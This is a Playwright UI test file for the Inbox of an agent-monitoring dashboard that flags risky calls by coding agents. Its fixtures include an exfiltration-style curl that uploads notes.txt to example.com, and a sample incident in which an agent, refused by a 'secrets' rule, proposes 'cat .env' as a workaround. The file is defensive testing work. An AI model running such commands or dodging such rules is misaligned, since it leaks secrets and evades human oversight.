// The Inbox listed the same incidents twice — "Recently" (a log) above "To look
// at" (the to-do) — and a tap on either opened the list of every incident. Now
// one list: each card says how it ended, the call itself and why, and opens
// that call in its run; what observe mode only recorded is one quiet line.
import { expect, test, type Page } from "@playwright/test";
import { goHash } from "./helpers";

test.use({ viewport: { width: 390, height: 844 } });

const ago = (ms: number) => new Date(Date.now() - ms).toISOString();
const NODE = "claude-code-LAPTOP-1a2b3c4d";
const CARD = { id: "dangerous:a", kind: "dangerous", ts: ago(60_000), node_id: NODE, run_id: "r-9", seq: 4,
  count: 3, status: "new", what: "sent out what came from outside text", where: "acme/shop",
  detail: "curl -s https://example.com/upload -d @notes.txt\nmore", cause_words: "sends a file out" };

async function plane(page: Page): Promise<{ handled: boolean }> {
  const st = { handled: false };
  await page.addInitScript(() => window.localStorage.setItem("axor-app", JSON.stringify({
    state: { connection: { mode: "adapter", tools: [], testBench: false }, journey: "coding" }, version: 0 })));
  await page.route("**/v1/plane/nodes", (r) => r.fulfill({ json: [{ node_id: NODE, desired: null, facts: [],
    reputation: null, probe: null, reported: null,
    profile: { kind: "coding", agent: "claude-code", developer: "dev", repo_label: "acme/shop" } }] }));
  await page.route("**/v1/plane/fleet", (r) => r.fulfill({ json: { nodes: [], since: ago(0),
    totals: { runs: 3, calls: 40, tainted: 0, denied: 0, lies: 0, active: 0 } } }));
  await page.route("**/v1/trees", (r) => r.fulfill({ json: { trees: [] } }));
  await page.route("**/v1/coding/brake", (r) => r.fulfill({ json: { on: false } }));
  await page.route("**/v1/remote/hosts", (r) => r.fulfill({ json: { hosts: [] } }));
  await page.route("**/v1/incidents**", (r) => {
    if (r.request().url().includes("/v1/incidents/status")) {
      st.handled = true;
      return r.fulfill({ json: { id: CARD.id, status: "looked_at" } });
    }
    return r.fulfill({ json: { new: { made_up: 0, dangerous: 1, would_refuse: 38, refused: 0 }, needs_a_look: 1,
      items: st.handled ? [] : [CARD] } });
  });
  await page.route("**/v1/inbox", async (r) => {
    // the Inbox read again after "Mark as handled" takes a while
    if (st.handled) await new Promise((ok) => setTimeout(ok, 1500));
    return r.fulfill({ json: { asks: [], held_messages: [], pair_requests: [], operator_keys: [], nodes: {}, total: 0,
      incidents: { new: st.handled ? 0 : 1, items: st.handled ? [] : [CARD] },
      observed: [{ node_id: NODE, day: new Date().toISOString().slice(0, 10), count: 37, where: "acme/shop", ids: ["w1"] },
        { node_id: `${NODE}-2`, day: new Date().toISOString().slice(0, 10), count: 1, where: "acme/shop", ids: ["w2"] }] } })
      .catch(() => undefined);
  });
  return st;
}

test("one list to look at: the call, why, and a tap opens that call — no Recently log", async ({ page }) => {
  await plane(page);
  await goHash(page, "inbox");
  const c = page.getByTestId("inbox-incident");
  await expect(c).toHaveCount(1);
  await expect(c).toContainText("sent out what came from outside text ×3");
  await expect(c.getByTestId("inbox-incident-call")).toHaveText("curl -s https://example.com/upload -d @notes.txt");
  await expect(c.getByTestId("inbox-incident-why")).toHaveText("sends a file out");
  // no second list of the same
  await expect(page.getByTestId("inbox-recently")).toHaveCount(0);
  // what observe mode recorded, of every session: one line, not one each
  await expect(page.getByTestId("inbox-observed-line")).toHaveCount(1);
  await expect(page.getByTestId("inbox-observed-line")).toContainText("38 calls ran that your rules would have stopped in acme/shop");
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390);
  await c.click();
  await expect(page).toHaveURL(/#\/explain\/r-9\?.*seq=4/);
  // and back where it was opened from: the Inbox, not Replay's search
  await expect(page.getByTestId("replay-back")).toHaveText("← Inbox");
  await page.getByTestId("replay-back").click();
  await expect(page).toHaveURL(/#\/inbox$/);
});

test("a coding menu has no Replay; one opened from outside leads back to the Inbox", async ({ page }) => {
  await plane(page);
  await goHash(page, "inbox");
  await page.getByTestId("menu-button").click();
  await expect(page.getByTestId("more-sheet")).toBeVisible();
  await expect(page.getByTestId("more-sheet").getByText("Replay", { exact: true })).toHaveCount(0);
  await goHash(page, "explain/r-9?seq=4");
  await page.reload();
  await expect(page.getByTestId("replay-back")).toHaveText("← Inbox");
  // a swipe right is the same way back
  const root = page.locator("div", { has: page.getByTestId("replay-back") }).filter({ has: page.locator("[data-tour=replay-picker]") }).last();
  await root.dispatchEvent("touchstart", { touches: [{ identifier: 1, clientX: 40, clientY: 300 }] });
  await root.dispatchEvent("touchend", { touches: [], changedTouches: [{ identifier: 1, clientX: 260, clientY: 305 }] });
  await expect(page).toHaveURL(/#\/inbox$/);
});

test("Mark as handled spins until the card is gone, not a second before", async ({ page }) => {
  const st = await plane(page);
  await goHash(page, "inbox");
  const settle = page.getByTestId("inbox-incident-settle");
  await settle.click();
  await expect.poll(() => st.handled).toBe(true);
  // the plane said yes; the Inbox is still being read: still busy, the card still there
  await page.waitForTimeout(600);
  await expect(page.getByTestId("inbox-incident")).toHaveCount(1);
  await expect(settle).toBeDisabled();
  await expect(page.getByTestId("inbox-incident")).toHaveCount(0);
});

test("a coding Inbox lists what puts the work in doubt, not every refusal held", async ({ page }) => {
  // "Inbox 99+" on a coding developer's phone: every refusal the rules held,
  // each a card to mark as looked at. A refusal held is no news; an agent
  // stopped on one asks ("allow once"). The plane says which are worth a look.
  await plane(page);
  const refused = Array.from({ length: 5 }, (_, n) => ({ ...CARD, id: `refused:${n}`, kind: "refused",
    what: "Bash", reason: "axor: rule 'secrets' refuses it" }));
  const lie = { ...CARD, id: "workaround:1", kind: "workaround", what: "proposed a workaround",
    detail: "cat .env", text: "run `! cat .env`", count: 1 };
  await page.route("**/v1/inbox", (r) => r.fulfill({ json: { asks: [], held_messages: [], pair_requests: [],
    operator_keys: [], nodes: {}, waiting: 0, to_look: 140, total: 140,
    incidents: { new: 140, items: refused, caught: { new: 1, items: [lie] } } } }));
  await goHash(page, "inbox");
  await expect(page.getByTestId("inbox-incident")).toHaveCount(1);
  await expect(page.getByTestId("inbox-incident")).toContainText("proposed a workaround");
  // nothing to page through to the other 139: they are on Incidents, under More
  await expect(page.getByText(/in Incidents →/)).toHaveCount(0);
  // the tab's quiet number counts the one, not the 140
  await expect(page.getByTestId("bar-badge-inbox")).toHaveText("1");
});
